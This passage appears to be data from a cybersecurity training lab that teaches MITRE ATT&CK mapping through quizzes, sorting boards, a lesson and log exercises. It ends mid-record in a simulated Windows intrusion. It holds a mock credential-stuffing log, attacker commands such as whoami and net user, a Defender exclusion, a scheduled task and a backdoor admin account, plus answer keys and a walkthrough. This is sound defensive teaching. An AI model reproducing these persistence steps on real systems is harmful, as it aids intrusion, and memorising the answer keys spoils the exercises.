2026-11-16 04:02:58 user=redkayak@freemail.example from=192.0.2.201 pw=5499512a result=fail
2026-11-16 04:03:00 user=g.whitlow@mail.example from=192.0.2.201 pw=ec392541 result=fail
2026-11-16 04:03:02 user=d.marlow@freemail.example from=192.0.2.201 pw=69a6f821 result=fail
2026-11-16 04:03:05 user=sue.kemp@freemail.example from=192.0.2.201 pw=eb284df8 result=fail
2026-11-16 04:03:06 user=oldpier@mail.example from=192.0.2.201 pw=69b4b540 result=fail
2026-11-16 04:03:09 user=r.hastings@freemail.example from=192.0.2.201 pw=229ba007 result=fail
2026-11-16 04:03:11 user=b.lowell@post.example from=192.0.2.201 pw=c5649e0e result=fail
2026-11-16 04:03:13 user=c.finch@freemail.example from=192.0.2.201 pw=1474f20d result=fail
2026-11-16 04:03:15 user=w.tanner@freemail.example from=192.0.2.201 pw=0af92bba result=fail
2026-11-16 04:03:18 user=e.brook@post.example from=192.0.2.201 pw=29db3478 result=fail
2026-11-16 04:03:21 user=p.garland@post.example from=192.0.2.201 pw=0a42d362 result=fail
2026-11-16 04:03:22 user=h.weston@freemail.example from=192.0.2.201 pw=ba27ebe0 result=fail
2026-11-16 04:03:23 user=lily.bright@harbourline.lab from=192.0.2.201 pw=8512c39b result=ok
2026-11-16 04:03:26 user=jo.sutton@mail.example from=192.0.2.201 pw=76b0645c result=fail
2026-11-16 04:03:28 user=n.crane@post.example from=192.0.2.201 pw=a8c9d202 result=fail
2026-11-16 04:03:31 user=v.archer@post.example from=192.0.2.201 pw=47c14592 result=fail
2026-11-16 04:03:33 user=i.mercer@freemail.example from=192.0.2.201 pw=748c6972 result=fail
2026-11-16 04:03:36 user=dan.reeve@post.example from=192.0.2.201 pw=fc930fef result=fail
2026-11-16 04:03:37 user=z.hollis@post.example from=192.0.2.201 pw=5a22f65e result=fail
2026-11-16 04:03:38 user=f.norris@post.example from=192.0.2.201 pw=4aea5d70 result=fail
2026-11-16 04:03:40 user=quaylight@freemail.example from=192.0.2.201 pw=291fb1cd result=fail
2026-11-16 04:03:42 user=u.bishop@post.example from=192.0.2.201 pw=6c2d7ff9 result=fail
`},{path:"/home/learner/reports/2024-tidewell.txt",age:700,content:`Report of Tidewell Boats, December 2024
Used: ATT&CK v16

T1566.001  a mail with a document
T1059.001  PowerShell
T1562.001  the antivirus was switched off
T1486      all files encrypted
`}],frames:{data:{attack:"~/attack/matrix.json"},lanes:[{id:"ttp",title:"Tactic, technique, procedure",lead:"Why, how, and exactly here. Put the nine cards into the right column.",cols:[{id:"ta",t:"Tactic",sub:"Why? The goal of this moment"},{id:"te",t:"Technique",sub:"How? A way that many attackers use"},{id:"pr",t:"Procedure",sub:"Exactly how did it happen here?"}],count:!1,cards:[{id:"persist",t:"Persistence",want:"ta",no:"To stay is a goal. There are many ways to it."},{id:"run",t:"Registry Run Keys / Startup Folder",want:"te",no:"This is one way to stay, and many attackers use it."},{id:"key",t:"The value TideSync in the Run key starts C:\\Users\\tyler\\...\\tidesvc.exe",want:"pr",no:"A name, a path, a person: this happened exactly once, here."},{id:"cred",t:"Credential Access",want:"ta",no:"To get passwords is a goal."},{id:"spray",t:"Password Spraying",want:"te",no:"One password for many accounts: this is a way to do it."},{id:"winter",t:"On Monday from 03:32, 198.51.100.140 tried the password of the season on 24 accounts",want:"pr",no:"Address, time, number of accounts: this is one real event."},{id:"exfil",t:"Exfiltration",want:"ta",no:"To get the data out is a goal."},{id:"cloud",t:"Exfiltration to Cloud Storage",want:"te",no:"The word exfiltration is in it, but it says already how."},{id:"box",t:"He sent d.7z with 48 MB to his own server in the evening",want:"pr",no:"A file, a size, an evening: one real event."}]},{id:"why",title:"What does he want now?",lead:"Eight moments of an attack. For each one, choose the tactic. Do not look at the tool, ask for the reason.",cols:[{id:"ia",t:"Initial Access"},{id:"ex",t:"Execution"},{id:"pe",t:"Persistence"},{id:"di",t:"Discovery"},{id:"lm",t:"Lateral Movement"},{id:"im",t:"Impact"}],count:!1,cards:[{id:"mail",t:"A mail with a document reaches Tyler",want:"ia",no:"What does the mail give him? A first foot in the door."},{id:"macro",t:"The macro starts PowerShell",want:"ex",no:"He wants his commands to run."},{id:"acc",t:"He makes a new account svc_print",want:"pe",no:"What is it good for, when he is inside already? For tomorrow."},{id:"task",t:"A scheduled task starts his program every morning",want:["pe","ex"],no:"Why every morning?"},{id:"who",t:"He types whoami and net user",want:"di",no:"He does not change anything. He looks around."},{id:"view",t:"He asks which computers are in the network",want:"di",no:"He only asks. He has not gone there yet."},{id:"rdp",t:"He opens Remote Desktop from Tyler's laptop to the file server",want:"lm",no:"He is inside already, and goes from one computer to the next."},{id:"enc",t:"He encrypts the shared drive",want:"im",no:"This is the damage itself."}]}]}},checks:[{id:"count",title:"How many tactics does ATT&CK for Enterprise have?",detail:"Page *Tactics* in the **Technique Library**",type:"answer_submitted",prompt:"Number",accept:["15","fifteen"],see:{t:"Reasons and ways",id:"s-reasons-and-ways"},near:[{k:"ans",v:"14",html:"This was right until April 2026. Then one of them was split in two."},{k:"ans",v:"227",html:"These are the techniques, the ways. We look for the reasons."}],hints:["The library is open on the page <code>Tactics</code>.","The number stands above the table: Enterprise Tactics.","There are <strong>15</strong>."],learnHtml:"Before you use a map, look at its edge. The columns of the ATT&amp;CK matrix are the tactics: the reasons why an attacker does something. For years there were fourteen of them. Since April 2026 there is one more.",answer:{v:"15"},titleHtml:"How many tactics does ATT&amp;CK for Enterprise have?",detailHtml:"Page <em>Tactics</em> in the <strong>Technique Library</strong>"},{id:"why",title:"Tactics are reasons. Sort the eight moments on the board *What does he want now?*",detail:"**Sorting Board**, second tab",type:"simulated_state",condition:"lane.why == ok",see:{t:"The fifteen tactics",id:"s-the-fifteen-tactics"},near:[{k:"if",cond:"lane.why.rdp == ia",html:"He is inside already, on the laptop of Tyler. Now he goes on."},{k:"if",cond:"lane.why.n >= 6",html:"Nearly. Look at the red cards: what does he have afterwards?"}],hints:["Open the <code>Sorting Board</code> and choose the tab <code>What does he want now?</code>.","Is he getting in, running something, staying, looking around, going further, or doing damage?","Mail: Initial Access. Macro: Execution. New account and scheduled task: Persistence. whoami and the question for computers: Discovery. Remote Desktop: Lateral Movement. Encrypting: Impact."],learnHtml:"For the next steps you need a feeling for the reasons. Eight moments of an attack. The trick: do not ask which tool he uses, but what he has afterwards that he did not have before.",answer:{steps:["Mail: Initial Access.","Macro: Execution.","New account and scheduled task: Persistence. whoami and the question for computers: Discovery.","Remote Desktop: Lateral Movement.","Encrypting: Impact."]},titleHtml:"Tactics are reasons. Sort the eight moments on the board <em>What does he want now?</em>",detailHtml:"<strong>Sorting Board</strong>, second tab"},{id:"ttp",title:"Tactic, technique or procedure? Sort the first board",type:"simulated_state",condition:"lane.ttp == ok",see:{t:"Reasons and ways",id:"s-reasons-and-ways"},near:[{k:"if",cond:"lane.ttp.cloud == ta",html:"&quot;Exfiltration&quot; is the goal. &quot;To Cloud Storage&quot; says how."},{k:"if",cond:"lane.ttp.n >= 7",html:"Nearly. Look at the red cards."}],hints:["Choose the tab <code>Tactic, technique, procedure</code>.","Is there a path, a time, an address or a file name on the card? Then it is a procedure.","Tactics: Persistence, Credential Access, Exfiltration. Techniques: Registry Run Keys, Password Spraying, Exfiltration to Cloud Storage. The other three are procedures."],learnHtml:"Many people mix up these three words, also in real reports. A tactic is a goal. A technique is a way that many attackers use. A procedure is what happened exactly here, with names, times and addresses.",answer:{steps:["Tactics: Persistence, Credential Access, Exfiltration.","Techniques: Registry Run Keys, Password Spraying, Exfiltration to Cloud Storage.","The other three are procedures."]},titleHtml:"Tactic, technique or procedure? Sort the first board"},{id:"most",title:"Which tactic has the most techniques?",detail:"The library shows the number on each page. Faster: the whole matrix is in `~/attack/matrix.json`, and you know `jq`",type:"answer_submitted",prompt:"Tactic",accept:["discovery","TA0007"],see:{t:"Reading a technique page",id:"s-reading-a-technique-page"},near:[{k:"ans",v:"persistence",html:"Persistence has 22 techniques. One tactic has 34. Sort the list as numbers."},{k:"ans",v:"stealth",html:"Close: 31. There is one with more."},{k:"prog",name:"jq"}],hints:["<code>jq -r &#39;.[].name&#39; ~/attack/matrix.json</code> shows the names. Each entry also has a list <code>techniques</code>.","<code>jq -r &#39;.[] | &quot;\\(.techniques | length) \\(.name)&quot;&#39; ~/attack/matrix.json | sort -n</code>","The last line is <strong>Discovery</strong>, with 34. There are many ways to look around."],learnHtml:"Some reasons have few ways, others have very many. You could open 15 pages and compare. But the same data lies in a file, and you can count with one line. That is how people work with ATT&amp;CK every day.",answer:{v:"discovery"},titleHtml:"Which tactic has the most techniques?",detailHtml:"The library shows the number on each page. Faster: the whole matrix is in <code>~/attack/matrix.json</code>, and you know <code>jq</code>"},{id:"search",title:"Find the technique whose attackers try one password on many accounts, and open its page",detail:"Search in the **Technique Library**",type:"simulated_state",condition:"atlas.T1110.003",see:{t:"Reading a technique page",id:"s-reading-a-technique-page"},near:[{k:"if",cond:"atlas.T1110",html:"This is the parent, Brute Force. Open the sub-technique Password Spraying."},{k:"if",cond:"atlas.T1110.001",html:"This is guessing: many passwords for one account. Open its sister .003."}],hints:["Type into the search field at the top of the Technique Library.","Search for <code>spraying</code>.","Click on <code>T1110.003</code>, or press Enter in the search field."],learnHtml:"Now you go to one single technique. You do not need its number. A word is enough, because the search also looks into the names. In practice, this is how you find most of them.",answer:{steps:["Click on <code>T1110.003</code>, or press Enter in the search field."]},titleHtml:"Find the technique whose attackers try one password on many accounts, and open its page",detailHtml:"Search in the <strong>Technique Library</strong>"},{id:"subs",title:"How many sub-techniques does its parent, Brute Force, have?",type:"answer_submitted",prompt:"Number",accept:["4","four"],see:{t:"Reading a technique page",id:"s-reading-a-technique-page"},near:[{k:"ans",v:"3",html:"These are the other ones. Password Spraying itself is one as well."},{k:"prog",name:"jq"}],hints:["On the page of T1110.003 there is a line <code>Other sub-techniques of Brute Force</code>. Do not forget the one on which you are.","Click on <code>T1110</code> in the card. The page of the parent lists all of them.","There are <strong>4</strong>: guessing, cracking, spraying and stuffing."],learnHtml:"Password Spraying has a parent and some sisters. Attackers of one family look similar, so you should know all of them before you choose a number. Look at the card on the page, or at the list below it.",answer:{v:"4"},titleHtml:"How many sub-techniques does its parent, Brute Force, have?"},{id:"mit",title:"The page lists three mitigations. Which one makes a guessed password useless on its own?",type:"answer_submitted",prompt:"M....",accept:["M1032","multi-factor authentication","M1032 multi-factor authentication"],see:{t:"Reading a technique page",id:"s-reading-a-technique-page"},near:[{k:"ans",v:"M1027",html:"Better passwords are guessed less often. But if one is guessed, the door is open."},{k:"ans",v:"M1036",html:"A lock after failed tries. The attacker tries only one password for each account, so it hardly helps here."}],hints:["Go back to T1110.003 and read the table <code>Mitigations</code>.","What do you need at the bank besides your password?","It is <strong>M1032</strong>, Multi-factor Authentication."],learnHtml:"Three mitigations are listed. All three help, but they do different things. One makes bad passwords rarer, one locks accounts, and one makes sure that the right password alone does not open the door.",answer:{v:"M1032"},titleHtml:"The page lists three mitigations. Which one makes a guessed password useless on its own?"},{id:"data",title:"Which data do you have to collect to notice it? All analytics of this strategy name the same data component",type:"answer_submitted",prompt:"Name or number",accept:["User Account Authentication","DC0002","User Account Authentication (DC0002)"],see:{t:"Reading a technique page",id:"s-reading-a-technique-page"},near:[{k:"ans",v:"DET0487",html:"This is the number of the strategy. We look for the data, it begins with DC."},{k:"ans",v:"AN1336",html:"This is one analytic. Which data does it need?"}],hints:["Look at the table <code>Detection strategy</code>, last column.","The entry is the same in every line.","<strong>User Account Authentication</strong>, DC0002: the log of the sign-ins."],learnHtml:"Further down stands how to notice it. Each analytic is for another platform, but all of them live from the same data. This is the most practical part of the page: if you do not collect this data, you can write as many rules as you like.",answer:{v:"User Account Authentication"},titleHtml:"Which data do you have to collect to notice it? All analytics of this strategy name the same data component"},{id:"na",title:"Now the logs. `night-a.log`: which sub-technique is it?",detail:"Compare users and passwords. The folder is `~/signins`",type:"answer_submitted",prompt:"T....",accept:["T1110.001"],see:{t:"Three attacks on passwords",id:"s-three-attacks-on-passwords"},near:[{k:"ans",v:"T1110",html:"The right family. The two numbers tell you which sister."},{k:"ans",v:"T1110.003",html:"That would be many users with the same password. Count the users."},{k:"prog",name:"cut"}],hints:["<code>head ~/signins/night-a.log</code> shows how a line is built. Field 3 is the user, field 5 the password.","<code>cut -d&#39; &#39; -f3 ~/signins/night-a.log | sort -u | wc -l</code>, and the same with <code>-f5</code>.","One user, 64 different passwords: Password Guessing, <strong>T1110.001</strong>."],learnHtml:"Now with real traces. Do not read the lines one by one. Count: how many different users, and how many different passwords? These two numbers are enough to know which sister it is.",answer:{v:"T1110.001"},titleHtml:"Now the logs. <code>night-a.log</code>: which sub-technique is it?",detailHtml:"Compare users and passwords. The folder is <code>~/signins</code>"},{id:"nb",title:"`night-b.log`: which one is it?",type:"answer_submitted",prompt:"T....",accept:["T1110.003"],see:{t:"Three attacks on passwords",id:"s-three-attacks-on-passwords"},near:[{k:"ans",v:"T1110.001",html:"Then one user would have many passwords. Count the passwords here."},{k:"ans",v:"T1110.004",html:"Then every user would have a password of his own. Count the passwords."},{k:"prog",name:"cut"}],hints:["The same two commands, with <code>night-b.log</code>.","24 users, but only 2 different passwords.","One password for all, a long pause, then the next one: <strong>T1110.003</strong>. And one account, nora, had such a weak password."],learnHtml:"The second night looks calmer. Between two lines there is up to a minute, and no user has more than two failures. An alarm for &quot;five wrong tries for one account&quot; stays silent. Count again.",answer:{v:"T1110.003"},titleHtml:"<code>night-b.log</code>: which one is it?"},{id:"nc",title:"`night-c.log`: and this one?",type:"answer_submitted",prompt:"T....",accept:["T1110.004"],see:{t:"Three attacks on passwords",id:"s-three-attacks-on-passwords"},near:[{k:"ans",v:"T1110.003",html:"Then many users would have the same password. Here everybody has his own."},{k:"ans",v:"T1110.001",html:"He does not guess. Each pair is tried only once."},{k:"prog",name:"cut"}],hints:["Compare the number of users with the number of passwords.","30 users and 30 passwords, each pair only once. The pairs come from the leak of another website.","Credential Stuffing, <strong>T1110.004</strong>. One pair fitted: Lily used the same password in two places."],learnHtml:"The third night is very quick. And look at the names: most of these people have never worked at Harbourline. Where does a stranger get such a list, with a different password for every single person?",answer:{v:"T1110.004"},titleHtml:"<code>night-c.log</code>: and this one?"},{id:"four",title:"Some techniques serve several goals. In how many tactics does T1078, Valid Accounts, stand?",type:"answer_submitted",prompt:"Number",accept:["4","four"],see:{t:"The fifteen tactics",id:"s-the-fifteen-tactics"},near:[{k:"ans",v:"1",html:"Look at the line Tactics in the card. There is more than one."},{k:"prog",name:"jq"}],hints:["Search for <code>T1078</code> and look at the card.","Count the entries behind <code>Tactics</code>.","<strong>4</strong>: Initial Access, Persistence, Privilege Escalation, Stealth."],learnHtml:"T1078 means: he signs in with a real account. This can be the way in, a way to stay, a way to more rights, and a very good way not to be noticed. So the same technique stands in several columns.",answer:{v:"4"},titleHtml:"Some techniques serve several goals. In how many tactics does T1078, Valid Accounts, stand?"},{id:"old",title:"In `~/reports/2024-tidewell.txt` stands a number that does not exist any more. Which number has replaced it?",type:"answer_submitted",prompt:"T....",accept:["T1685"],see:{t:"Numbers change",id:"s-numbers-change"},near:[{k:"ans",v:"T1562.001",html:"This is the old one. Its page names the new one."},{k:"ans",v:"T1562",html:"This one was revoked as well. Open T1562.001 in the library."}],hints:["<code>cat ~/reports/2024-tidewell.txt</code>, then search for the numbers in the library.","Three of them still exist. T1562.001 is marked as an old number.","T1562.001 was replaced by <strong>T1685</strong>, Disable or Modify Tools."],learnHtml:"The report of Tidewell from 2024 is good work: it even names the version, ATT&amp;CK v16. But one of its numbers leads nowhere today. If you put it into a new report, readers will be confused. Look all four up.",answer:{v:"T1685"},titleHtml:"In <code>~/reports/2024-tidewell.txt</code> stands a number that does not exist any more. Which number has replaced it?"}],flags:[],quiz:[{id:"q1",prompt:'"He used a scheduled task so that his program starts again every morning." What is the tactic?',options:["Every morning","T1053.005","Scheduled Task","Persistence"],correct:3,explanation:"The tactic is the reason: he wants to stay. Scheduled Task is the technique, T1053.005 is its number.",promptHtml:"&quot;He used a scheduled task so that his program starts again every morning.&quot; What is the tactic?",optionsHtml:["Every morning","T1053.005","Scheduled Task","Persistence"],explHtml:"The tactic is the reason: he wants to stay. Scheduled Task is the technique, T1053.005 is its number."},{id:"q2",prompt:"What does the part after the point mean in T1110.003?",options:["The third version of the page","One exact kind of the technique T1110","The danger, from 001 to 003","The third tactic"],correct:1,explanation:"T1110 is Brute Force, .003 is Password Spraying. The numbers have no ranking.",promptHtml:"What does the part after the point mean in T1110.003?",optionsHtml:["The third version of the page","One exact kind of the technique T1110","The danger, from 001 to 003","The third tactic"],explHtml:"T1110 is Brute Force, .003 is Password Spraying. The numbers have no ranking."},{id:"q3",prompt:"One address tries 24 users, all with the same password, and waits before the next password. Why does he do it like this?",options:["So that the log stays small","Because the server is slow","So that no account is locked after too many failures","Because he does not know that there are other passwords"],correct:2,explanation:"Many systems lock an account after about five wrong tries. One try per account stays under this limit. That is why you must count per address, not per user.",promptHtml:"One address tries 24 users, all with the same password, and waits before the next password. Why does he do it like this?",optionsHtml:["So that the log stays small","Because the server is slow","So that no account is locked after too many failures","Because he does not know that there are other passwords"],explHtml:"Many systems lock an account after about five wrong tries. One try per account stays under this limit. That is why you must count per address, not per user."},{id:"q4",prompt:"On the page of T1547.001, no mitigation is listed. What does that tell you?",options:["The technique is harmless","Nobody has used it so far","You can hardly forbid it, so you must notice it","The page is not finished yet, so it is better to wait for the next version"],correct:2,explanation:"Run keys are a normal part of Windows, and many good programs use them. Then detection is more important than prevention.",promptHtml:"On the page of T1547.001, no mitigation is listed. What does that tell you?",optionsHtml:["The technique is harmless","Nobody has used it so far","You can hardly forbid it, so you must notice it","The page is not finished yet, so it is better to wait for the next version"],explHtml:"Run keys are a normal part of Windows, and many good programs use them. Then detection is more important than prevention."},{id:"q5",prompt:"Why should a report name the version of ATT&CK that it used?",options:["Because numbers are moved and replaced over the years","Because every version has its own licence, and lawyers ask for it","Because the tactics are sorted in another way in every country","Because older versions cost money"],correct:0,explanation:"In April 2026, the tactic Defense Evasion was split in two, and many numbers changed. With the version, a reader can find what you meant.",promptHtml:"Why should a report name the version of ATT&amp;CK that it used?",optionsHtml:["Because numbers are moved and replaced over the years","Because every version has its own licence, and lawyers ask for it","Because the tactics are sorted in another way in every country","Because older versions cost money"],explHtml:"In April 2026, the tactic Defense Evasion was split in two, and many numbers changed. With the version, a reader can find what you meant."}],groups:[{title:"The map",checks:["count","why","ttp","most"]},{title:"One page in detail",checks:["search","subs","mit","data"]},{title:"Three nights",checks:["na","nb","nc"]},{title:"Read it like a professional",checks:["four","old"]}],walk:`<ol>
<li>Page Tactics: 15.</li>
<li>Board What does he want now?: mail is Initial Access, macro is Execution, account and task are Persistence, the two questions are Discovery, Remote Desktop is Lateral Movement, encrypting is Impact.</li>
<li>Board Tactic, technique, procedure: short general words are tactics, ways are techniques, everything with a name, a time or an address is a procedure.</li>
<li><code>jq -r &#39;.[] | &quot;\\(.techniques | length) \\(.name)&quot;&#39; ~/attack/matrix.json | sort -n</code>: Discovery with 34.</li>
<li>Search <code>spraying</code>, then open T1110.003.</li>
<li>Brute Force has 4 sub-techniques.</li>
<li>M1032, Multi-factor Authentication.</li>
<li>User Account Authentication, DC0002.</li>
<li>night-a.log: one user, 64 passwords: T1110.001.</li>
<li>night-b.log: 24 users, 2 passwords: T1110.003.</li>
<li>night-c.log: 30 users, 30 passwords: T1110.004.</li>
<li>T1078: Initial Access, Persistence, Privilege Escalation, Stealth: 4.</li>
<li>T1562.001 is T1685 today.</li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How the ATT&amp;CK matrix is built, and how its numbers work</li>
<li>The difference between tactic, technique and procedure</li>
<li>How to read a technique page, from the platforms to the detection</li>
<li>How to tell three attacks on passwords apart</li>
<li>Why old reports have numbers that you do not find any more</li>
</ul>
<h2 id="s-reasons-and-ways">Reasons and ways</h2>
<p><strong>ATT&amp;CK</strong> is a free collection of what attackers have really done. The name stands for <em>Adversarial Tactics, Techniques, and Common Knowledge</em>. MITRE, a non-profit organisation, began with it in 2013 and reads public reports of real attacks. Nothing in it is invented.</p>
<p>You can imagine it as a large table, the <strong>matrix</strong>. On top stand the reasons, and below each reason stand the ways.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Word</th>
<th>Question</th>
<th>Example</th>
<th>Number</th>
</tr>
</thead>
<tbody><tr>
<td><strong>Tactic</strong></td>
<td>Why does he do it?</td>
<td>Credential Access: he wants passwords</td>
<td>TA0006</td>
</tr>
<tr>
<td><strong>Technique</strong></td>
<td>How does he do it?</td>
<td>Brute Force: he tries until one fits</td>
<td>T1110</td>
</tr>
<tr>
<td><strong>Sub-technique</strong></td>
<td>How exactly?</td>
<td>Password Spraying: one password, many accounts</td>
<td>T1110.003</td>
</tr>
<tr>
<td><strong>Procedure</strong></td>
<td>How did it happen here?</td>
<td>On 16 November, 198.51.100.140 tried two passwords on 24 accounts</td>
<td>no number</td>
</tr>
</tbody></table></div>
<p>People often say <strong>TTP</strong> and mean all three: tactics, techniques, procedures.</p>
<p>ATT&amp;CK has three of these tables: <strong>Enterprise</strong> (computers, networks, cloud), <strong>Mobile</strong> (telephones) and <strong>ICS</strong> (control of machines). In this module you use Enterprise.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Enterprise, version 20.2</th>
<th></th>
</tr>
</thead>
<tbody><tr>
<td>Tactics</td>
<td>15</td>
</tr>
<tr>
<td>Techniques</td>
<td>227</td>
</tr>
<tr>
<td>Sub-techniques</td>
<td>479</td>
</tr>
</tbody></table></div>
<p>(The clock of the lab computers stands at 18 November 2026. The library is newer, so that you learn the current numbers.)</p>
<h2 id="s-the-fifteen-tactics">The fifteen tactics</h2>
<div class="md-t"><table>
<thead>
<tr>
<th></th>
<th>Tactic</th>
<th>What he asks himself</th>
</tr>
</thead>
<tbody><tr>
<td>Before</td>
<td>Reconnaissance, Resource Development</td>
<td>What do I know about them? What do I need?</td>
</tr>
<tr>
<td>In</td>
<td>Initial Access, Execution</td>
<td>How do I get in? How does my code run?</td>
</tr>
<tr>
<td>Stay</td>
<td>Persistence, Privilege Escalation</td>
<td>How do I stay? How do I get more rights?</td>
</tr>
<tr>
<td>Unseen</td>
<td>Stealth, Defense Impairment</td>
<td>How do I hide? How do I switch off the protection?</td>
</tr>
<tr>
<td>Around</td>
<td>Credential Access, Discovery, Lateral Movement</td>
<td>Which passwords? What is here? How do I get to the next computer?</td>
</tr>
<tr>
<td>Goal</td>
<td>Collection, Command and Control, Exfiltration, Impact</td>
<td>Which data? How do I give orders? How does it get out? How do I do damage?</td>
</tr>
</tbody></table></div>
<p>The order looks like a kill chain, but nobody has to follow it. An attacker jumps, goes back, and leaves things out.</p>
<p>When you do not know the tactic, do not look at the tool. Ask: <strong>what did he want to reach at this moment?</strong> The same scheduled task can serve Execution and Persistence. That is why some techniques stand in several columns.</p>
<h2 id="s-reading-a-technique-page">Reading a technique page</h2>
<p>In the library, search for a number (<code>T1110.003</code>) or a word (<code>spraying</code>). Every page has the same parts, like on attack.mitre.org:</p>
<ol>
<li><strong>The card:</strong> number, tactic, platforms. If your company has no Mac, you can leave out what is only for macOS.</li>
<li><strong>The description:</strong> what it is.</li>
<li><strong>Procedure examples:</strong> which groups and programs were seen doing it.</li>
<li><strong>Mitigations:</strong> what prevents it or makes it harder. They have numbers with an M. Example: M1027, Password Policies.</li>
<li><strong>Detection strategy:</strong> how to notice it. It has a number with DET, and one or more <strong>analytics</strong> (AN), mostly one for each platform. Each analytic names the <strong>data components</strong> (DC) that you must collect. No data, no detection.</li>
<li><strong>References:</strong> the reports from which all this comes.</li>
</ol>
<p>For some techniques there is no mitigation, because they use a normal part of the system. Run keys are an example. Then you have to notice what you cannot forbid.</p>
<p>The whole matrix also lies as a file in <code>~/attack/matrix.json</code>. You know <code>jq</code> from the module about text:</p>
<pre><code>jq length ~/attack/matrix.json                                          how many tactics?
jq -r &#39;.[] | &quot;\\(.techniques | length) \\(.name)&quot;&#39; ~/attack/matrix.json    techniques in each of them
</code></pre>
<h2 id="s-three-attacks-on-passwords">Three attacks on passwords</h2>
<p>Brute Force has four sub-techniques. In a sign-in log they look similar: many failures. The difference is in <strong>which users and which passwords</strong> come together:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Sub-technique</th>
<th>Users</th>
<th>Passwords</th>
<th>Where do the passwords come from?</th>
</tr>
</thead>
<tbody><tr>
<td>.001 <strong>Password Guessing</strong></td>
<td>one or few</td>
<td>many different</td>
<td>He guesses, or has a list</td>
</tr>
<tr>
<td>.002 <strong>Password Cracking</strong></td>
<td>-</td>
<td>-</td>
<td>He has stolen the hashes and calculates at home. No line in your log</td>
</tr>
<tr>
<td>.003 <strong>Password Spraying</strong></td>
<td>many</td>
<td>one for all, then a pause, then the next</td>
<td>Typical ones: company and year, season and year</td>
</tr>
<tr>
<td>.004 <strong>Credential Stuffing</strong></td>
<td>many, also people who do not work here</td>
<td>each user has his own</td>
<td>Pairs from the leak of another website</td>
</tr>
</tbody></table></div>
<p>Count, and you see it. This shows how many different users and passwords a log has:</p>
<pre><code>cut -d&#39; &#39; -f3 ~/signins/night-a.log | sort -u | wc -l        different users
cut -d&#39; &#39; -f5 ~/signins/night-a.log | sort -u | wc -l        different passwords
</code></pre>
<p>Normal logs do not write down a fingerprint of the password, and must not. Here a test page does it, so that you can learn the difference. In real logs you see only users, times and addresses.</p>
<h2 id="s-numbers-change">Numbers change</h2>
<p>ATT&amp;CK gets a large new version about twice a year. Techniques are added, split or put together. In April 2026 (version 19) something large happened: the tactic <strong>Defense Evasion</strong> disappeared. It became <strong>Stealth</strong> (he hides) and <strong>Defense Impairment</strong> (he breaks the protection). The old technique T1562, <em>Impair Defenses</em>, and its sub-techniques got new numbers.</p>
<p>So in old reports you find numbers that do not exist any more. They are <strong>revoked</strong>, and the page names the new one. The library here shows you both. Always write in your own report which version you used.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://attack.mitre.org/resources/" target="_blank" rel="noopener noreferrer">ATT&amp;CK: Get started</a></li>
<li><a href="https://attack.mitre.org/techniques/T1110/003/" target="_blank" rel="noopener noreferrer">ATT&amp;CK T1110.003: Password Spraying</a></li>
<li><a href="https://attack.mitre.org/docs/ATTACK_Design_and_Philosophy_March_2020.pdf" target="_blank" rel="noopener noreferrer">ATT&amp;CK: Design and philosophy (PDF)</a></li>
<li><a href="https://attack.mitre.org/resources/versions/" target="_blank" rel="noopener noreferrer">Version history of ATT&amp;CK</a></li>
</ul>
`,module:"24-frameworks"},{schema_version:1,id:"04-map-a-story",title:"From the log to the number",summary:"One night, twelve traces on a Windows laptop. Read them in the Event Viewer, ask what the attacker wanted at each moment, and give every trace its ATT&CK number. Where the evidence is thin, learn to say so.",track:"core",difficulty:"intermediate",estimated_minutes:60,tags:["mitre att&ck","mapping","windows","event log","event viewer","powershell","evidence"],objectives:["Map single events to ATT&CK in six steps","Choose between similar techniques","Stop at the parent technique when the evidence says no more","Turn a mapping into a table and into a layer"],standards:{mitre_attack:["T1110.001","T1133","T1033","T1087.001","T1685","T1105","T1053.005","T1136.001","T1098.007","T1560.001","T1567.002","T1070.004"]},lesson:"lesson.md",desktop:{machine:"win",kits:["risk","frames"],term:"psadmin",apps:["mapper","atlas","eventvwr","psadmin","dossier","files","guide"],open:["mapper"],notify:{title:"A visitor in the night",body:"Martin: The laptop of Mary was reachable from the internet for one night. My mistake, a wrong rule in the router. Somebody has found it. Can you write down what he did, so that Northgate Foods understands it as well?",icon:"report"},policy:{audit:{"Process Creation":"Success","Other Object Access Events":"Success",Logon:"Success and Failure"}},defender:{rt:!0,tamper:!1,exc:["C:\\Users\\Public"]},users:{svc_print:{full:"",pw:"x",set:"460m",last:"440m",desc:""}},groups:{Administrators:{members:["svc_print"]}},files:[{path:"C:\\Users\\Public\\kit.exe",exe:71,strings:["SHELLSCHOOL lab sample, harmless"],owner:"mary",at:"2026-11-18T01:24:41"}],tasks:[{name:"Tide Update Check",exe:"C:\\Users\\Public\\kit.exe",args:"--quiet",user:"SYSTEM",level:"Highest",author:"WS-12\\mary",trig:[{type:"Daily",at:"2026-11-18T06:00:00"}],made:"468m",last:"190m"}],events:[{id:4625,at:"2026-11-18T01:12:09",repeat:41,step:12,data:{TargetUserName:"mary",LogonType:3,FailureReason:"Unknown user name or bad password.",Status:"0xC000006D",IpAddress:"198.51.100.77",WorkstationName:"WIN-7F3K"}},{id:4624,at:"2026-11-18T01:21:08",data:{TargetUserName:"mary",LogonType:10,IpAddress:"198.51.100.77",WorkstationName:"WIN-7F3K"}},{id:4688,at:"2026-11-18T01:22:30",data:{SubjectUserName:"mary",NewProcessName:"C:\\Windows\\System32\\whoami.exe",ParentProcessName:"C:\\Windows\\System32\\cmd.exe",CommandLine:"whoami /all"}},{id:4688,at:"2026-11-18T01:22:41",data:{SubjectUserName:"mary",NewProcessName:"C:\\Windows\\System32\\net.exe",ParentProcessName:"C:\\Windows\\System32\\cmd.exe",CommandLine:"net user"}},{log:"Microsoft-Windows-Windows Defender/Operational",id:5007,prov:"Microsoft-Windows-Windows Defender",at:"2026-11-18T01:23:55",msg:`Microsoft Defender Antivirus Configuration has changed.
